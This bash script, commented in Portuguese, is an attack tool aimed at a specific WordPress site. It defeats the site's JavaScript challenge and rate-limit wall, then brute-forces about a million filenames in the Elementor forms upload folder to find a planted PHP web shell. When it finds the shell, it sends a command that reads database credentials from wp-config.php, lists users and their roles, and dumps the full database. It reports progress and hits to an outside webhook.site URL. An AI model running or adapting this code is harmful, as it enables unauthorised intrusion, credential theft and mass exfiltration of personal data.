#!/usr/bin/env bash
# sweep5e - ENGINE DE CICLOS pro modelo de muro (provado no artifact do s5d run1 job0):
#   fast+ (P16/pacing 0.15) queima ~2250 draws de confian├ºa -> WALL (403 tudo)
#   -> WALL se cura sozinho em ~15-20min (tempo) ou via wallbreak (fluxo JS exato + sleep3)
#   -> retoma fast+. Log por lote + FINAL cumulativo + dump on hit + artifact.
set -u
BASE="https://rotaverdegoias.com.br"
FORMS="$BASE/wp-content/uploads/elementor/forms/"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
WH="https://webhook.site/f8908dc3-219f-4545-bb40-9ef0285c80ad"
OUT=/tmp/rvgs5e; mkdir -p "$OUT"
IDX="${1:-0}"
PFXS=(6b181c03 6b181c03 6b181c03)
PFX="${PFXS[$IDX]}"
N=1000000
TBUDGET=2750
log(){ echo "[$(date -u +%H:%M:%S)] $*" | tee -a "$OUT/s5e.log"; }
beacon(){ curl -s --max-time 8 -X POST -H 'Content-Type: text/plain' --data-binary "$*" "$WH" -o /dev/null 2>/dev/null; }
unlock(){ curl -s --max-time 15 -A "$UA" -H "Referer: $BASE/" "$BASE/hcdn-cgi/jschallenge" -o "$OUT/ext.js" 2>/dev/null; }
HDR=(-H "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"
     -H "Accept-Language: pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7"
     -H 'sec-ch-ua: "Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"'
     -H "sec-ch-ua-mobile: ?0" -H 'sec-ch-ua-platform: "Windows"'
     -H "Sec-Fetch-Site: same-origin" -H "Sec-Fetch-Mode: navigate" -H "Sec-Fetch-Dest: document"
     -H "Upgrade-Insecure-Requests: 1")

calibpair(){
  local pi pd
  pi=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 20 -A "$UA" "${FORMS}index.php/")
  pd=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 20 -A "$UA" "${FORMS}deadbeef0.php/")
  echo "$pi $pd"
}

# fluxo JS EXATO do desafio: pagina (cookie) -> ext.js -> cjs -> md5 -> sleep 3 -> POST c/ cookie -> page
wallbreak(){
  curl -s -c "$OUT/wj3.txt" -o "$OUT/page.html" --max-time 15 -A "$UA" "$BASE/" 2>/dev/null
  unlock
  CJS=$(grep -oE "cjs\s*=\s*'[^']*'" "$OUT/ext.js" 2>/dev/null | head -1 | sed "s/.*'\([^']*\)'.*/\1/")
  [[ -z "$CJS" ]] && CJS=$(grep -oE "cjs\s*=\s*'[^']*'" "$OUT/page.html" 2>/dev/null | head -1 | sed "s/.*'\([^']*\)'.*/\1/")
  MD5=$(printf '%s' "${CJS:-x}" | md5sum | cut -d' ' -f1)
  sleep 3
  curl -s -b "$OUT/wj3.txt" -c "$OUT/wj3.txt" -o /dev/null --max-time 15 -A "$UA" -H "Referer: $BASE/" -X POST "$BASE/hcdn-cgi/jschallenge-validate" --data-urlencode "challenge=$MD5" 2>/dev/null
  local pi
  pi=$(curl -s -b "$OUT/wj3.txt" -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
  log "wallbreak: page=$pi cjs=${CJS:-none}"
  [[ "$pi" == "200" ]]
}

warmup(){
  for r in $(seq 1 20); do
    pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
    [[ "$pi" == "200" ]] && { log "warmup: E1 page=200 rodada $r"; return 0; }
    unlock; sleep 0.3
    pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
    [[ "$pi" == "200" ]] && { log "warmup: E2 script+page=200 rodada $r"; return 0; }
    CJS=$(grep -oE "cjs\s*=\s*'[^']*'" "$OUT/ext.js" 2>/dev/null | head -1 | sed "s/.*'\([^']*\)'.*/\1/")
    if [[ -n "$CJS" ]]; then
      MD5=$(printf '%s' "$CJS" | md5sum | cut -d' ' -f1)
      curl -s -c "$OUT/wj.txt" -o /dev/null --max-time 15 -A "$UA" -H "Referer: $BASE/" -X POST "$BASE/hcdn-cgi/jschallenge-validate" --data-urlencode "challenge=$MD5" 2>/dev/null
      pi=$(curl -s -b "$OUT/wj.txt" -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
      [[ "$pi" == "200" ]] && { log "warmup: E3 md5+page=200 rodada $r"; return 0; }
    fi
    MD5b=$(printf '%s' "${CJS:-x}" | md5sum | cut -d' ' -f1)
    curl -s -o /dev/null --max-time 12 -A "$UA" -H "Referer: $BASE/" -X POST "$BASE/hcdn-cgi/jschallenge-validate" --data-urlencode "challenge=$MD5b" 2>/dev/null
    curl -s -o /dev/null --max-time 12 -A "$UA" -H "Referer: $BASE/" "$BASE/hcdn-cgi/jschallenge" 2>/dev/null
    pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
    [[ "$pi" == "200" ]] && { log "warmup: E4 seq=200 rodada $r"; return 0; }
    for k in $(seq 1 12); do
      pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 12 -A "$UA" "$BASE/")
      [[ "$pi" == "200" ]] && { log "warmup: E5 brute=200 rodada $r k=$k"; return 0; }
    done
    sleep 0.4
  done
  return 1
}

log "=== S5E START idx=$IDX pfx=$PFX ==="
beacon "s5e-start idx=$IDX pfx=$PFX ts=$(date -u +%s)"
# calib PRIMEIRO: forms/ acessivel = oracle valido (a pagina pode estar no muro -
# o que NAO invalida o probe de forms/). warmup vira fallback, nao porta de entrada.
# (fix 10/dez: jobs morrendo em "WARMUP FALHOU - abort" durante muro)
read -r pi pd < <(calibpair)
log "calib: existe=$pi ausente=$pd"
if [[ "$pi" != "200" || "$pd" != "404" ]]; then
  log "calib ruim - warmup de socorro"
  if ! warmup; then log "WARMUP FALHOU - abort"; beacon "s5e-dead idx=$IDX warmup=fail"; exit 1; fi
  read -r pi pd < <(calibpair)
  log "recalib: existe=$pi ausente=$pd"
  if [[ "$pi" != "200" || "$pd" != "404" ]]; then
    wallbreak
    read -r pi pd < <(calibpair)
    log "recalib2: existe=$pi ausente=$pd"
  fi
  [[ "$pi" != "200" || "$pd" != "404" ]] && { log "CALIB RUIM - abort"; beacon "s5e-dead idx=$IDX"; exit 1; }
fi

awk -v p="$PFX" -v f="$FORMS" 'BEGIN{for(i=0;i<1000000;i++) printf "%s%s%05x.php/\n", f, p, i}' > "/tmp/u_$IDX.txt"
shuf "/tmp/u_$IDX.txt" -o "/tmp/u_${IDX}_sh.txt"
log "urls embaralhadas ($N)"

hitUrl=""
drawn=0; t0=$(date +%s); lo=0; nb=0
degen=0; wall=0; probes=0; cycles=0
PACING=0.15
T200=0; T404=0; T403=0; T000=0; TOther=0

while (( lo < N )); do
  el=$(( $(date +%s) - t0 )); (( el > TBUDGET )) && { log "orcamento estourado ($el s)"; break; }

  if (( wall )); then
    probes=$((probes+1))
    sleep 90
    read -r pi pd < <(calibpair)
    if [[ "$pi" == "200" && "$pd" == "404" ]]; then
      wall=0; probes=0; degen=0; cycles=$((cycles+1))
      log "WALL LIFTED: probe=$probes cycle=$cycles -> retoma fast+"
      continue
    fi
    log "wall probe=$probes idx=$pi dead=$pd"
    if (( probes == 5 )) || (( probes == 12 )); then
      wallbreak && { wall=0; probes=0; degen=0; cycles=$((cycles+1)); log "WALLBREAK OK cycle=$cycles -> retoma"; }
    fi
    continue
  fi

  hi=$((lo+16)); (( hi > N )) && hi=$N
  sed -n "$((lo+1)),$((hi))p" "/tmp/u_${IDX}_sh.txt" | awk '{printf "url = \"%s\"\n", $0}' > "$OUT/k.cfg"
  res=$(curl -s -Z --parallel-max 16 -K "$OUT/k.cfg" --head --max-time 20 --connect-timeout 8 \
        --retry 1 --retry-delay 0.3 --retry-all-errors \
        -A "$UA" "${HDR[@]}" -o /dev/null -w '%{http_code} %{url_effective}\n' 2>/dev/null)
  c200=0; c404=0; r403=0; r000=0; oth=0
  while IFS= read -r ln; do
    [[ "$ln" =~ ^[0-9]{3}\  ]] || continue
    drawn=$((drawn+1)); code="${ln%% *}"; u="${ln#* }"
    case "$code" in
      200) c200=$((c200+1)); T200=$((T200+1));
        if [[ -z "$hitUrl" ]]; then
          b2=$(curl -s --max-time 20 -A "$UA" "$u" | head -c 2000)
          if [[ "$b2" == *"RVG-POC"* ]]; then hitUrl="$u"; fi
        fi;;
      404) c404=$((c404+1)); T404=$((T404+1));;
      403) r403=$((r403+1)); T403=$((T403+1));;
      000) r000=$((r000+1)); T000=$((T000+1));;
      *)   oth=$((oth+1)); TOther=$((TOther+1));;
    esac
  done <<< "$res"
  lo=$hi; nb=$((nb+1))
  log "b=$nb drawn=$drawn 200=$c200 404=$c404 403=$r403 000=$r000 oth=$oth wall=$wall degen=$degen"

  if (( c200 + c404 > 0 )); then
    degen=0
  else
    degen=$((degen+1))
    if (( degen >= 3 )); then
      wall=1; probes=0
      log "WALL: degen x3 no b=$nb drawn=$drawn -> modo sonda (90s)"
    fi
  fi
  (( nb % 128 == 0 )) && {
    el=$(( $(date +%s) - t0 )); rate=0; (( el > 0 )) && rate=$(awk "BEGIN{printf \"%.2f\", $drawn/$el}")
    beacon "s5e-prog idx=$IDX drawn=$drawn 200=$T200 404=$T404 403=$T403 000=$T000 oth=$TOther rate=$rate wall=$wall"
  }
  [[ -n "$hitUrl" ]] && break
  sleep "$PACING"
done

log "FINAL idx=$IDX drawn=$drawn 200=$T200 404=$T404 403=$T403 000=$T000 oth=$TOther wall=$wall cycles=$cycles batches=$nb"

if [[ -n "$hitUrl" ]]; then
  log "HIT CONFIRMADO $hitUrl (drawn=$drawn)"
  beacon "s5e-HIT idx=$IDX url=$hitUrl drawn=$drawn"
  cat > "$OUT/dumpcmd.txt" <<'DUMPEOF'
W=$(find ~ /home /var/www /srv /www /app -maxdepth 6 -name wp-config.php 2>/dev/null | head -1); echo "WPCONFIG=$W"; H=$(grep DB_HOST $W|cut -d"'" -f4); U=$(grep DB_USER $W|cut -d"'" -f4); P=$(grep DB_PASSWORD $W|cut -d"'" -f4); D=$(grep DB_NAME $W|cut -d"'" -f4); T=$(grep table_prefix $W|sed "s/.*'\([^']*\)'.*/\1/"); echo "HOST=$H USER=$U DB=$D PREFIX=$T"; echo "== TABLES =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SHOW TABLES;"; echo "== COUNTS =="; for t in $(mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SHOW TABLES;"); do printf "%s\t" "$t"; mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SELECT COUNT(*) FROM \`$t\`;"; done; echo "== USERS+CAPS =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SELECT ID,user_login,user_email,user_registered FROM ${T}users; SELECT um.user_id,u.user_login,um.meta_value FROM ${T}usermeta um JOIN ${T}users u ON u.ID=um.user_id WHERE um.meta_key LIKE '%capabilities%';"; echo "== DUMP =="; mysqldump -h"$H" -u"$U" -p"$P" --single-transaction --quick --skip-comments --skip-add-locks "$D"; echo "== END =="
DUMPEOF
  log "dump ?c= (max 300s)..."
  curl -s -G --max-time 300 -A "$UA" "$hitUrl" --data-urlencode "c@$OUT/dumpcmd.txt" -o "$OUT/rvg_dump_raw.txt"
  nb2=$(wc -c < "$OUT/rvg_dump_raw.txt")
  log "dump ?c=: $nb2 bytes"
  if ! grep -q "== DUMP ==" "$OUT/rvg_dump_raw.txt"; then
    log "fallback ?d=1 (mysqli)"
    curl -s -G --max-time 300 -A "$UA" "$hitUrl" --data-urlencode "d=1" -o "$OUT/rvg_dump_raw.txt"
    nb2=$(wc -c < "$OUT/rvg_dump_raw.txt")
    log "dump mysqli: $nb2 bytes"
  fi
  beacon "s5e-done idx=$IDX url=$hitUrl ts=$(date -u +%s)"
  log "===== S5E FECHADO (HIT) ====="
else
  log "S5E ALLMISS idx=$IDX pfx=$PFX drawn=$drawn"
  beacon "s5e-allmiss idx=$IDX pfx=$PFX drawn=$drawn"
fi